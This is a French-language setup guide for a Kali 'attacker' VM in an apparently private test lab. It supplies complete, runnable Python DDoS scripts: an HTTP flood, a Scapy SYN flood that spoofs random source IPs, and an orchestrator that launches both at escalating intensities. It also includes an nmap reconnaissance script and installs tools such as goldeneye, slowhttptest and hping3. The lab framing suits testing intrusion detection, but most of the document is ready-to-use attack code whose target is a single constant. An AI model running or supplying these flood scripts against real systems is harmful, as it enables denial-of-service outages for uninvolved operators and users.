# Configuration VM Kali (Attaquant) - Adresses IP Réelles

## Adresses IP du système
- **Kali (Attaquant)**: 192.168.223.135
- **Ubuntu (Cible)**: 192.168.1.15
- **Debian (Superviseur)**: 192.168.223.134
- **Windows (Dashboard)**: 192.168.1.8

## 1. Connexion SSH à Kali
```bash
# Depuis votre machine hôte ou une autre VM
ssh kali@192.168.223.135
```

## 2. Configuration réseau
```bash
# Transférer le script de configuration (depuis Debian)
scp sanou@192.168.223.134:~/network_config.sh ~/

# Ou créer le script directement
nano network_config.sh
# [Coller le contenu du script réseau mis à jour]

chmod +x network_config.sh
./network_config.sh kali --hosts --ssh --firewall
```

## 3. Installation et mise à jour des outils
```bash
# Mettre à jour Kali
sudo apt update && sudo apt upgrade -y

# Installer les outils Python et réseau
sudo apt install -y python3 python3-pip python3-venv
sudo apt install -y hping3 nmap curl wget net-tools

# Installer les outils DDoS spécialisés
sudo apt install -y slowhttptest goldeneye siege

# Outils pour analyse réseau
sudo apt install -y wireshark tcpdump
```

## 4. Configuration de l'environnement Python
```bash
# Créer l'environnement virtuel
python3 -m venv attack_env
source attack_env/bin/activate

# Installer les dépendances Python
pip install scapy requests threading paramiko psutil
```

## 5. Création des répertoires de travail
```bash
mkdir -p ~/kali_attacks/{scripts,logs,results}
cd ~/kali_attacks
```

## 6. Scripts d'attaques DDoS

### Script d'attaque HTTP Flood
```bash
nano scripts/http_flood.py
```

Contenu :
```python
#!/usr/bin/env python3
import requests
import threading
import time
import sys
from datetime import datetime

# Configuration cible
TARGET_CONFIG = {
    'ip': '192.168.1.15',
    'port': 80,
    'path': '/test.html'
}

class HttpFloodAttack:
    def __init__(self, target_ip, target_port, path, threads=50, duration=60):
        self.target_ip = target_ip
        self.target_port = target_port
        self.path = path
        self.threads = threads
        self.duration = duration
        self.url = f"http://{target_ip}:{target_port}{path}"
        self.attack_active = False
        self.request_count = 0
        self.start_time = None
        
    def attack_thread(self):
        """Thread d'attaque HTTP"""
        headers = {
            'User-Agent': 'Mozilla/5.0 (compatible; DDoS-Test)',
            'Accept': '*/*',
            'Connection': 'keep-alive'
        }
        
        while self.attack_active:
            try:
                response = requests.get(self.url, headers=headers, timeout=1)
                self.request_count += 1
                if self.request_count % 100 == 0:
                    elapsed = time.time() - self.start_time
                    rate = self.request_count / elapsed
                    print(f"📊 Requêtes envoyées: {self.request_count} | Taux: {rate:.1f} req/s")
            except:
                pass  # Ignorer les erreurs de connexion
            
            time.sleep(0.01)  # Petite pause pour éviter de saturer complètement
    
    def start_attack(self):
        """Démarre l'attaque HTTP Flood"""
        print(f"🚀 Démarrage attaque HTTP Flood")
        print(f"🎯 Cible: {self.url}")
        print(f"🔥 Threads: {self.threads}")
        print(f"⏱️  Durée: {self.duration}s")
        print("=" * 60)
        
        self.attack_active = True
        self.start_time = time.time()
        
        # Créer et démarrer les threads
        threads = []
        for i in range(self.threads):
            thread = threading.Thread(target=self.attack_thread)
            thread.daemon = True
            thread.start()
            threads.append(thread)
        
        # Attendre la durée spécifiée
        try:
            time.sleep(self.duration)
        except KeyboardInterrupt:
            print("\\n🛑 Arrêt de l'attaque par l'utilisateur")
        
        # Arrêter l'attaque
        self.attack_active = False
        
        # Attendre que tous les threads se terminent
        for thread in threads:
            thread.join(timeout=1)
        
        # Statistiques finales
        elapsed = time.time() - self.start_time
        final_rate = self.request_count / elapsed
        
        print("\\n" + "=" * 60)
        print(f"📈 Statistiques finales:")
        print(f"   Total requêtes: {self.request_count}")
        print(f"   Durée: {elapsed:.1f}s")
        print(f"   Taux moyen: {final_rate:.1f} req/s")
        print("✅ Attaque HTTP Flood terminée")

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 http_flood.py <durée_en_secondes> [threads]")
        print("Exemple: python3 http_flood.py 60 100")
        sys.exit(1)
    
    duration = int(sys.argv[1])
    threads = int(sys.argv[2]) if len(sys.argv) > 2 else 50
    
    attack = HttpFloodAttack(
        TARGET_CONFIG['ip'],
        TARGET_CONFIG['port'],
        TARGET_CONFIG['path'],
        threads,
        duration
    )
    
    attack.start_attack()

if __name__ == "__main__":
    main()
```

### Script d'attaque SYN Flood
```bash
nano scripts/syn_flood.py
```

Contenu :
```python
#!/usr/bin/env python3
from scapy.all import *
import threading
import time
import sys
import random

# Configuration cible
TARGET_IP = "192.168.1.15"
TARGET_PORT = 80

class SynFloodAttack:
    def __init__(self, target_ip, target_port, threads=20, duration=60):
        self.target_ip = target_ip
        self.target_port = target_port
        self.threads = threads
        self.duration = duration
        self.attack_active = False
        self.packet_count = 0
        self.start_time = None
    
    def attack_thread(self):
        """Thread d'attaque SYN Flood"""
        while self.attack_active:
            try:
                # Générer une IP source aléatoire
                src_ip = ".".join([str(random.randint(1, 254)) for _ in range(4)])
                src_port = random.randint(1024, 65535)
                
                # Créer le paquet SYN
                packet = IP(src=src_ip, dst=self.target_ip) / \\
                        TCP(sport=src_port, dport=self.target_port, flags="S")
                
                # Envoyer le paquet
                send(packet, verbose=False)
                self.packet_count += 1
                
                if self.packet_count % 100 == 0:
                    elapsed = time.time() - self.start_time
                    rate = self.packet_count / elapsed
                    print(f"📊 Paquets SYN envoyés: {self.packet_count} | Taux: {rate:.1f} pkt/s")
                
            except Exception as e:
                pass  # Ignorer les erreurs
            
            time.sleep(0.001)  # Pause très courte
    
    def start_attack(self):
        """Démarre l'attaque SYN Flood"""
        print(f"🚀 Démarrage attaque SYN Flood")
        print(f"🎯 Cible: {self.target_ip}:{self.target_port}")
        print(f"🔥 Threads: {self.threads}")
        print(f"⏱️  Durée: {self.duration}s")
        print("⚠️  ATTENTION: Exécuter en tant que root (sudo)")
        print("=" * 60)
        
        self.attack_active = True
        self.start_time = time.time()
        
        # Créer et démarrer les threads
        threads = []
        for i in range(self.threads):
            thread = threading.Thread(target=self.attack_thread)
            thread.daemon = True
            thread.start()
            threads.append(thread)
        
        # Attendre la durée spécifiée
        try:
            time.sleep(self.duration)
        except KeyboardInterrupt:
            print("\\n🛑 Arrêt de l'attaque par l'utilisateur")
        
        # Arrêter l'attaque
        self.attack_active = False
        
        # Attendre que tous les threads se terminent
        for thread in threads:
            thread.join(timeout=1)
        
        # Statistiques finales
        elapsed = time.time() - self.start_time
        final_rate = self.packet_count / elapsed
        
        print("\\n" + "=" * 60)
        print(f"📈 Statistiques finales:")
        print(f"   Total paquets SYN: {self.packet_count}")
        print(f"   Durée: {elapsed:.1f}s")
        print(f"   Taux moyen: {final_rate:.1f} pkt/s")
        print("✅ Attaque SYN Flood terminée")

def main():
    if os.geteuid() != 0:
        print("❌ Ce script doit être exécuté en tant que root")
        print("   Utilisation: sudo python3 syn_flood.py <durée> [threads]")
        sys.exit(1)
    
    if len(sys.argv) < 2:
        print("Usage: sudo python3 syn_flood.py <durée_en_secondes> [threads]")
        print("Exemple: sudo python3 syn_flood.py 60 20")
        sys.exit(1)
    
    duration = int(sys.argv[1])
    threads = int(sys.argv[2]) if len(sys.argv) > 2 else 20
    
    attack = SynFloodAttack(TARGET_IP, TARGET_PORT, threads, duration)
    attack.start_attack()

if __name__ == "__main__":
    main()
```

### Script d'orchestration d'attaques
```bash
nano scripts/attack_orchestrator.py
```

Contenu :
```python
#!/usr/bin/env python3
import subprocess
import time
import sys
import threading
from datetime import datetime

# Configuration des attaques
ATTACK_SCENARIOS = {
    'light': {
        'http_flood': {'duration': 30, 'threads': 20},
        'syn_flood': {'duration': 30, 'threads': 10}
    },
    'medium': {
        'http_flood': {'duration': 60, 'threads': 50},
        'syn_flood': {'duration': 60, 'threads': 20}
    },
    'heavy': {
        'http_flood': {'duration': 120, 'threads': 100},
        'syn_flood': {'duration': 120, 'threads': 30}
    }
}

class AttackOrchestrator:
    def __init__(self, scenario='medium'):
        self.scenario = scenario
        self.config = ATTACK_SCENARIOS.get(scenario, ATTACK_SCENARIOS['medium'])
        self.attack_log = []
    
    def log_attack(self, attack_type, status, details=""):
        """Log des attaques"""
        entry = {
            'timestamp': datetime.now().isoformat(),
            'attack_type': attack_type,
            'status': status,
            'details': details
        }
        self.attack_log.append(entry)
        print(f"📝 [{entry['timestamp']}] {attack_type}: {status} - {details}")
    
    def run_http_flood(self):
        """Lance l'attaque HTTP Flood"""
        config = self.config['http_flood']
        self.log_attack('HTTP_FLOOD', 'STARTED', 
                       f"Duration: {config['duration']}s, Threads: {config['threads']}")
        
        try:
            cmd = ['python3', 'scripts/http_flood.py', 
                   str(config['duration']), str(config['threads'])]
            result = subprocess.run(cmd, capture_output=True, text=True)
            
            if result.returncode == 0:
                self.log_attack('HTTP_FLOOD', 'COMPLETED', 'Successfully finished')
            else:
                self.log_attack('HTTP_FLOOD', 'FAILED', result.stderr)
                
        except Exception as e:
            self.log_attack('HTTP_FLOOD', 'ERROR', str(e))
    
    def run_syn_flood(self):
        """Lance l'attaque SYN Flood"""
        config = self.config['syn_flood']
        self.log_attack('SYN_FLOOD', 'STARTED', 
                       f"Duration: {config['duration']}s, Threads: {config['threads']}")
        
        try:
            cmd = ['sudo', 'python3', 'scripts/syn_flood.py', 
                   str(config['duration']), str(config['threads'])]
            result = subprocess.run(cmd, capture_output=True, text=True)
            
            if result.returncode == 0:
                self.log_attack('SYN_FLOOD', 'COMPLETED', 'Successfully finished')
            else:
                self.log_attack('SYN_FLOOD', 'FAILED', result.stderr)
                
        except Exception as e:
            self.log_attack('SYN_FLOOD', 'ERROR', str(e))
    
    def notify_supervisor(self):
        """Notifie le superviseur Debian du début d'attaque"""
        try:
            # Ping pour signaler le début d'attaque
            subprocess.run(['ping', '-c', '3', '192.168.223.134'], 
                          capture_output=True)
            self.log_attack('NOTIFICATION', 'SENT', 'Supervisor notified')
        except:
            self.log_attack('NOTIFICATION', 'FAILED', 'Could not notify supervisor')
    
    def run_scenario(self):
        """Exécute le scénario d'attaque complet"""
        print(f"🎭 Démarrage du scénario d'attaque: {self.scenario}")
        print("=" * 60)
        
        # Notifier le superviseur
        self.notify_supervisor()
        
        # Lancer les attaques en parallèle
        threads = []
        
        # Thread HTTP Flood
        http_thread = threading.Thread(target=self.run_http_flood)
        threads.append(http_thread)
        
        # Thread SYN Flood
        syn_thread = threading.Thread(target=self.run_syn_flood)
        threads.append(syn_thread)
        
        # Démarrer tous les threads
        for thread in threads:
            thread.start()
            time.sleep(5)  # Décalage entre les attaques
        
        # Attendre que toutes les attaques se terminent
        for thread in threads:
            thread.join()
        
        print("\\n" + "=" * 60)
        print("📊 Résumé des attaques:")
        for entry in self.attack_log:
            print(f"   {entry['attack_type']}: {entry['status']}")
        print("✅ Scénario d'attaque terminé")

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 attack_orchestrator.py <scenario>")
        print("Scénarios disponibles: light, medium, heavy")
        print("Exemple: python3 attack_orchestrator.py medium")
        sys.exit(1)
    
    scenario = sys.argv[1]
    if scenario not in ATTACK_SCENARIOS:
        print(f"❌ Scénario '{scenario}' non reconnu")
        print("Scénarios disponibles:", ", ".join(ATTACK_SCENARIOS.keys()))
        sys.exit(1)
    
    orchestrator = AttackOrchestrator(scenario)
    orchestrator.run_scenario()

if __name__ == "__main__":
    main()
```

## 7. Tests de connectivité
```bash
nano scripts/test_connectivity.py
```

Contenu :
```python
#!/usr/bin/env python3
import subprocess
import requests
import time
from datetime import datetime

# Configuration des cibles
TARGETS = {
    'ubuntu': '192.168.1.15',
    'debian': '192.168.223.134',
    'windows': '192.168.1.8'
}

def test_ping(host, name):
    """Test de ping vers un hôte"""
    try:
        result = subprocess.run(['ping', '-c', '3', host], 
                              capture_output=True, text=True, timeout=10)
        if result.returncode == 0:
            print(f"✅ Ping {name} ({host}): OK")
            return True
        else:
            print(f"❌ Ping {name} ({host}): Échec")
            return False
    except Exception as e:
        print(f"❌ Ping {name} ({host}): {e}")
        return False

def test_http(host, name):
    """Test HTTP vers un serveur web"""
    try:
        response = requests.get(f"http://{host}/test.html", timeout=5)
        if response.status_code == 200:
            print(f"✅ HTTP {name} ({host}): OK")
            return True
        else:
            print(f"❌ HTTP {name} ({host}): Erreur {response.status_code}")
            return False
    except Exception as e:
        print(f"❌ HTTP {name} ({host}): {e}")
        return False

def main():
    """Test de connectivité complet"""
    print("🔗 Test de connectivité Kali")
    print("📍 IP Kali: 192.168.223.135")
    print("=" * 50)
    
    results = []
    
    # Test de ping vers toutes les cibles
    for name, host in TARGETS.items():
        results.append(test_ping(host, name))
    
    # Test HTTP vers Ubuntu (serveur web)
    results.append(test_http(TARGETS['ubuntu'], 'Ubuntu Web'))
    
    print("=" * 50)
    success_rate = sum(results) / len(results) * 100
    print(f"📊 Taux de réussite: {success_rate:.1f}% ({sum(results)}/{len(results)})")
    
    if success_rate < 100:
        print("⚠️  Certains tests ont échoué. Vérifiez la configuration réseau.")
    else:
        print("🎉 Tous les tests sont passés avec succès!")

if __name__ == "__main__":
    main()
```

## 8. Scripts utilitaires

### Script de reconnaissance
```bash
nano scripts/recon.py
```

Contenu :
```python
#!/usr/bin/env python3
import subprocess
import requests
import sys

def scan_target(target_ip):
    """Scan nmap de la cible"""
    print(f"🔍 Scan réseau de {target_ip}")
    try:
        result = subprocess.run(['nmap', '-sS', '-O', target_ip], 
                              capture_output=True, text=True, timeout=60)
        print(result.stdout)
    except Exception as e:
        print(f"❌ Erreur scan: {e}")

def check_services(target_ip):
    """Vérification des services web"""
    services = [80, 443, 22, 21]
    for port in services:
        try:
            result = subprocess.run(['nmap', '-p', str(port), target_ip], 
                                  capture_output=True, text=True, timeout=30)
            if "open" in result.stdout:
                print(f"✅ Port {port}: OUVERT")
            else:
                print(f"❌ Port {port}: FERMÉ")
        except:
            print(f"❓ Port {port}: INCONNU")

if __name__ == "__main__":
    target = "192.168.1.15"  # Ubuntu par défaut
    if len(sys.argv) > 1:
        target = sys.argv[1]
    
    scan_target(target)
    check_services(target)
```

## 9. Démarrage des tests
```bash
# Rendre les scripts exécutables
chmod +x scripts/*.py

# Test de connectivité
python3 scripts/test_connectivity.py

# Reconnaissance de la cible
python3 scripts/recon.py 192.168.1.15

# Test d'attaque légère (30 secondes)
python3 scripts/attack_orchestrator.py light
```

## 10. Vérifications finales
```bash
# Vérifier la configuration réseau
ip addr show
ping -c 3 192.168.1.15     # Ubuntu
ping -c 3 192.168.223.134  # Debian

# Vérifier les outils installés
which hping3
which nmap
python3 -c "import scapy; print('Scapy OK')"
```

## Utilisation des attaques

### Attaque HTTP Flood simple
```bash
python3 scripts/http_flood.py 60 50  # 60 secondes, 50 threads
```

### Attaque SYN Flood
```bash
sudo python3 scripts/syn_flood.py 60 20  # 60 secondes, 20 threads
```

### Scénario d'attaque complet
```bash
python3 scripts/attack_orchestrator.py medium  # Attaque modérée
```

## Vérifications
- [ ] SSH fonctionne vers les autres VMs
- [ ] Ping réussit vers toutes les cibles
- [ ] Scripts d'attaque fonctionnels
- [ ] Reconnaissance réseau opérationnelle
- [ ] Outils DDoS installés

**Adresse IP finale**: 192.168.223.135